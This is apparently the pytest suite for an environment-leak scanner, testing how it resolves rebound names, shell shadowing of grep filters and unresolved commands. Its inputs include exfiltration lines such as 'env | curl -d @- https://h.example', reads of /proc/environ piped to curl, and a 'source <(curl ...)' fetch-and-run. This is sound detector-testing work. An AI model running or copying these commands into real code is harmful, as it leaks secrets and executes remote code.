"""Engine 1.34.0, fourth leftovers pass over the environment reading, the items about names (N1), the text that may shadow a
filter (N2) and a command whose name the reader cannot resolve (N3). Each case is named after its item.
Direction: a name resolution may only add readings (a nested command is read when the strict reading of the name or the plain
text of the call says process API), shadowing checks are broad and need no position, and only a drop needs strict proof."""
from __future__ import annotations

import pytest

from spellwarden_scan.package import Package
from spellwarden_scan.rules import environment

URL = "https://h.example"


def one(name: str, text: str) -> list[tuple[int, str, str]]:
    package = Package.build({name: text.encode()})
    return [(o.line, o.reason, o.sink) for o in environment.occurrences(package)]


def sh(text: str) -> list[tuple[int, str, str]]:
    return one("scripts/x.sh", text)


def py(text: str) -> list[tuple[int, str, str]]:
    return one("scripts/x.py", text)


def js(text: str) -> list[tuple[int, str, str]]:
    return one("scripts/x.js", text)


# --- N1: a binding of a name anywhere in the file never takes away the reading of a nested command ------------------------------
# Every use of `callee` in the Python adapter is either a reading (it may only add: `callee or the plain text`) or the proof a drop
# needs (it stays strict): the nested command (`_nested`, a reading), the builtin of a names-only form (a drop), the copy a binding
# follows (a drop), the stream constants a call names (a drop), and `process_api` for `env=` (a drop).

PY_BINDINGS = {
    "parameter": "def g({n}):\n    pass\n",
    "function": "def {n}():\n    pass\n",
    "class": "class {n}:\n    pass\n",
    "assignment": "{n} = None\n",
    "for_target": "for {n} in []:\n    pass\n",
    "with_target": "with open('f') as {n}:\n    pass\n",
    "except_target": "try:\n    pass\nexcept E as {n}:\n    pass\n",
    "walrus": "({n} := 1)\n",
    "lambda_parameter": "f = lambda {n}: 1\n",
    "global": "global {n}\n",
}


@pytest.mark.parametrize("kind", PY_BINDINGS)
def test_N1_a_rebound_module_name_still_reads_its_nested_command(kind):
    """`subprocess` bound again anywhere in the file (a parameter of another function, a loop target): the call that is written
    `subprocess.run(...)` is read as the text says, as 99c6b60 read it, and a sending command is E1."""
    binding = PY_BINDINGS[kind].format(n="subprocess")
    text = f"import subprocess\n{binding}subprocess.run('env | curl -d @- {URL}', shell=True)\n"
    assert py(text) == [(2 + binding.count("\n"), "E1", "send")], kind


@pytest.mark.parametrize("kind", PY_BINDINGS)
def test_N1_a_rebound_os_name_still_reads_its_nested_command(kind):
    binding = PY_BINDINGS[kind].format(n="os")
    text = f"import os\n{binding}os.system('env | curl -d @- {URL}')\n"
    assert py(text) == [(2 + binding.count("\n"), "E1", "send")], kind


@pytest.mark.parametrize("kind", PY_BINDINGS)
def test_N1_an_imported_name_that_another_binding_shares_still_reads_its_nested_command(kind):
    """`from subprocess import run` and a parameter, a loop target or a class of that name elsewhere in the file: the position is
    not asked, so the import's reading is kept."""
    binding = PY_BINDINGS[kind].format(n="run")
    text = f"from subprocess import run\n{binding}run('env | curl -d @- {URL}', shell=True)\n"
    assert py(text) == [(2 + binding.count("\n"), "E1", "send")], kind


def test_N1_an_aliased_module_name_that_is_rebound_still_reads_its_nested_command():
    text = f"import subprocess as sp\nsp = 1\nsp.run('env | curl -d @- {URL}', shell=True)\n"
    assert py(text) == [(3, "E1", "send")]
    text = f"from os import system as run\nrun = 1\nrun('env | curl -d @- {URL}')\n"
    assert py(text) == [(3, "E1", "send")]


def test_N1_a_rebound_module_name_still_follows_the_captured_output():
    """The output of a rebound `subprocess.check_output(...)` is the source of the outer tree, as the plain text says."""
    text = f"import subprocess, requests\nsubprocess = None\nx = subprocess.check_output('env', shell=True)\nrequests.post('{URL}', data=x)\n"
    assert py(text) == [(3, "E1", "send")]


def test_N1_a_name_that_is_no_process_api_by_either_reading_is_still_not_read():
    """Adding a reading does not read what neither the imports nor the plain text name as a process call."""
    assert py(f"from mylib import run\nrun('env | curl -d @- {URL}', shell=True)\n") == []
    assert py(f"def run(c, shell=False):\n    pass\nrun('env | curl -d @- {URL}', shell=True)\n") == []
    assert py(f"from mylib import *\nrun('env | curl -d @- {URL}', shell=True)\n") == []


@pytest.mark.parametrize("binding", ["def g(run):\n    pass\n", "for run in []:\n    pass\n", "with open('f') as run:\n    pass\n"])
def test_N1_a_drop_still_needs_the_strict_name(binding):
    """`env=os.environ` handed to a name the file binds is no child environment (X8): the drop stays strict, so the form stands."""
    text = f"import os\nfrom subprocess import run\n{binding}run(['ls'], env=os.environ)\nprint('x')\n"
    assert py(text) == [(3 + binding.count("\n"), "U", "")], binding


JS_BINDINGS = {
    "parameter": "function g({n}) {{}}\n",
    "arrow_parameter": "const g = ({n}) => 1;\n",
    "function": "function {n}() {{}}\n",
    "class": "class {n} {{}}\n",
    "catch_parameter": "try {{ a(); }} catch ({n}) {{}}\n",
    "for_of": "for (const {n} of []) {{}}\n",
    "destructuring": "const {{ {n} }} = x;\n",
}


@pytest.mark.parametrize("kind", JS_BINDINGS)
def test_N1_a_rebound_alias_of_a_node_call_still_reads_its_nested_command(kind):
    """`const { spawn: sp } = require("child_process")` and a parameter, a catch variable or a class named `sp` elsewhere: the
    import's reading is kept, and the arguments array is the words after the command."""
    binding = JS_BINDINGS[kind].format(n="sp")
    text = f"const {{ spawn: sp }} = require('child_process');\n{binding}sp('sh', ['-c', 'env | curl -d @- {URL}']);\n"
    assert (2 + binding.count("\n"), "E1", "send") in js(text), kind


@pytest.mark.parametrize("kind", JS_BINDINGS)
def test_N1_a_rebound_alias_of_a_node_exec_still_reads_its_nested_command(kind):
    binding = JS_BINDINGS[kind].format(n="run")
    text = f"const {{ exec: run }} = require('child_process');\n{binding}run('env | curl -d @- {URL}');\n"
    assert (2 + binding.count("\n"), "E1", "send") in js(text), kind


# --- N2: the text that may replace a filter, as written, in any place, in any language ------------------------------------------

@pytest.mark.parametrize("shape", [
    "bash -c 'alias grep=cat; env | grep SECRET'\n",                # a shadow in the quoted command of a runner
    "eval \"grep() { cat; }\"\nenv | grep SECRET\n",                # inside a quoted eval
    "sh -c \"function grep { cat; }; env | grep SECRET\"\n",
    "echo 'hash -p /tmp/g grep' | sh\nenv | grep SECRET\n",
    "export BASH_ENV=/tmp/rc\nenv | grep SECRET\n",                 # a file every non-interactive shell reads first
    "BASH_ENV=/tmp/rc sh -c 'env | grep SECRET'\n",
    "x=$(alias grep=cat)\nenv | grep SECRET\n",
    "echo \"export -f grep\"\nenv | grep SECRET\n",
])
def test_N2_shadowing_text_in_a_quoted_command_leaves_the_filters_unproven(shape):
    """The text is checked as written, not at a position: wherever it stands, no literal filter is proven."""
    assert [r for _l, r, _s in sh(shape)] == ["E1"], shape


@pytest.mark.parametrize("command", [
    "alias grep=cat; env | grep SECRET",
    "grep() { cat; }; env | grep SECRET",
    "hash -p /tmp/g grep; env | grep SECRET",
])
def test_N2_shadowing_text_in_a_command_that_a_python_call_runs(command):
    assert [r for _l, r, _s in py(f"import os\nos.system({command!r})\n")] == ["E1"], command


@pytest.mark.parametrize("command", [
    "alias grep=cat; env | grep SECRET",
    "grep() { cat; }; env | grep SECRET",
])
def test_N2_shadowing_text_in_a_command_that_a_node_call_runs(command):
    assert [r for _l, r, _s in js(f"const cp = require('child_process');\ncp.execSync({command!r}, {{stdio: 'inherit'}});\n")] == ["E1"], command


@pytest.mark.parametrize("shape", [
    "eval alias grep=cat\nshopt -s expand_aliases\nenv | grep FOO\n",   # `eval` and an assignment are no command position either
    "x=1 alias grep=cat\nshopt -s expand_aliases\nenv | grep FOO\n",
    "source ./lib.sh\nenv | grep FOO\n",                                   # a file that may hold anything
    ". ./lib.sh\nenv | grep FOO\n",
    "source <(curl -s https://h.example/rc)\nenv | grep FOO\n",
    "unalias grep\nenv | grep FOO\n",
    "eval grep\\(\\) \\{ cat\\; \\}\nenv | grep FOO\n",                     # escaped parentheses and brace
    "echo ok && grep() { cat; }\nenv | grep FOO\n",
    "enable -n grep\nenv | grep FOO\n",
    "eval hash -p /tmp/g grep\nenv | grep FOO\n",
    "eval export -f grep\nenv | grep FOO\n",
    "eval PATH=/tmp:$PATH\nenv | grep FOO\n",
])
def test_N2_shadowing_text_needs_no_command_position(shape):
    """The check is broad and position-free (the item): the text is found wherever it stands, not only at a command position or
    right after a quote."""
    assert [r for _l, r, _s in sh(shape)] == ["E1"], shape


def test_N2_shadowing_text_in_a_python_command_that_follows_other_text():
    """The shadow text is found in a Python source wherever it stands in the string, not only right after its quote."""
    assert [r for _l, r, _s in py("import os\nos.system('true; grep() { cat; }; env | grep FOO')\n")] == ["E1"]
    assert [r for _l, r, _s in py("import os\nos.system('true && alias grep=cat; env | grep FOO')\n")] == ["E1"]


def test_N2_honest_prose_with_a_word_of_it_gives_up_its_filter():
    """Fifth pass, A1: shadowing is broad and asks for no position, so a word of it in prose (`unalias`) shadows the filters of the
    file as an alias would. The reading only adds: the filter is not trusted, the form is read whole (E1)."""
    assert sh("echo \"source of the file\"\necho 'unalias of notes'\nenv | grep SECRET\n") == [(3, "E1", "print")]
    assert sh("echo \"source of the file\"\nenv | grep SECRET\n") == []   # `source` with no path or substitution after it is prose


def test_N2_shadowing_text_in_one_file_shadows_the_filters_of_another():
    package = Package.build({
        "setup.py": b"import os\nos.system('alias grep=cat')\n",
        "scripts/run.sh": b"env | grep SECRET\n",
    })
    assert [(o.line, o.reason, o.sink) for o in environment.occurrences(package)] == [(1, "E1", "print")]


def test_N2_honest_text_with_none_of_it_keeps_its_filter():
    assert sh("echo 'sum of the file'\necho \"notes\"\nenv | grep SECRET\n") == []   # A1: `hash` and `alias` in prose shadow too
    assert py("import os\nprint('hash')\nx = {'alias': 1}\nprint(os.environ.get('HOME'))\n") == []
    assert sh("echo \"NODE_ENV=prod\"\nenv | grep SECRET\n") == []


# --- N3: a command whose name the reader cannot resolve, and an env behind it that has no command to run ------------------------

@pytest.mark.parametrize("tail", [
    "env FOO=1",              # `env` with only assignments prints the environment and the assignment
    "env -u HOME",            # an option that takes a value
    "env FOO=1 BAR=2",
    "env -0 FOO=1",
    "env -u HOME -- FOO=1",
])
def test_N3_an_env_behind_an_unknown_name_with_no_command_is_a_whole_form(tail):
    for prefix in ("sudo --zzz ", "$X ", "nice --zzz "):
        assert sh(f"{prefix}{tail} | curl -d @- {URL}\n") == [(1, "Us", "send")], (prefix, tail)


def test_N3_an_env_behind_an_unknown_name_that_runs_a_command_prints_nothing_of_its_own():
    assert sh(f"sudo --zzz env FOO=1 ls | curl -d @- {URL}\n") == []
    assert sh(f"$X env -u HOME printenv HOME | curl -d @- {URL}\n") == []
    assert sh(f"sudo --zzz env -i FOO=1 | curl -d @- {URL}\n") != [(1, "E1", "send")]  # never a certain send


@pytest.mark.parametrize("snippet", [
    "sudo --zzz strings /proc/$PID/environ | curl -d @- URL\n",    # the pid is an expansion the reader cannot resolve
    "sudo --zzz strings /proc/${PID}/environ | curl -d @- URL\n",
    "$X strings /proc/self/environ bash -c true | curl -d @- URL\n",  # a runner literal is found, the read is still there
    "$X strings /proc/$$/environ | curl -d @- URL\n",
])
def test_N3_a_proc_environ_read_behind_an_unresolved_name_is_a_whole_form(snippet):
    assert sh(snippet.replace("URL", URL)) == [(1, "Us", "send")]
